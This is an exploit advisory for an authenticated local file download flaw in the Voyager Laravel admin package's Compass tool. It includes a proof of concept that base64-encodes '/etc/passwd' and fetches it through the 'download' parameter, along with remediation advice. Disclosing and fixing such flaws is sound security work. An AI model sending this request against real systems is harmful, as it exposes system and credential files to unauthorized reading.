# 📂 Voyager Laravel – Authenticated Local File Download via Compass Tool

> Exploit Title: Voyager Laravel Authentication Local File Download  
> Exploit Author: Khunerable  
> Vendor Homepage: [voyager.devdojo.com](https://voyager.devdojo.com) | [GitHub](https://github.com/thedevdojo/voyager)  
> Tested on: Windows 11, Windows NT 10.0  
> Date: 2024-11-21  

---

## 🚨 Vulnerability Summary

Voyager (Laravel admin package) exposes an authenticated endpoint `/admin/compass` that includes a file download feature. An attacker with valid admin credentials can exploit this by sending a request to:

```
/admin/compass?download=<base64_encoded_path>
```

This vulnerability allows authenticated users to **download arbitrary files from the local filesystem**, by bypassing proper file path restrictions using **Base64-encoded file paths**.

---

## 📌 Affected Component

- **Component**: Compass developer tool (`/admin/compass`)
- **Access Level**: Authenticated admin user
- **Impact**: Local File Disclosure

---

## 🧪 Proof of Concept (PoC)

1. Log in to the Voyager admin dashboard.
2. Navigate to `/admin/compass`
3. Use the download functionality with a `download` parameter and supply a base64-encoded file path.

### 🔐 Example:

To download `/etc/passwd`, encode it in base64:

```
echo -n "/etc/passwd" | base64
L2V0Yy9wYXNzd2Q=
```

Then access the following URL:

```
http://localhost/admin/compass?download=L2V0Yy9wYXNzd2Q=
```

If successful, the file will be downloaded and shown directly in the browser or triggered as a file download.

---

## 🛠 Recommendations

- Block or disable Compass in production environments
- Validate and restrict file download paths
- Add proper authorization and access control on internal tooling endpoints
- Avoid exposing developer tools to the internet

---

## ⚠️ Disclaimer

This information is provided for educational and authorized security research purposes only. Do not attempt to exploit this vulnerability on systems you do not own or have explicit permission to test.

---

## 🧠 Credits

Discovered by: **Khunerable**
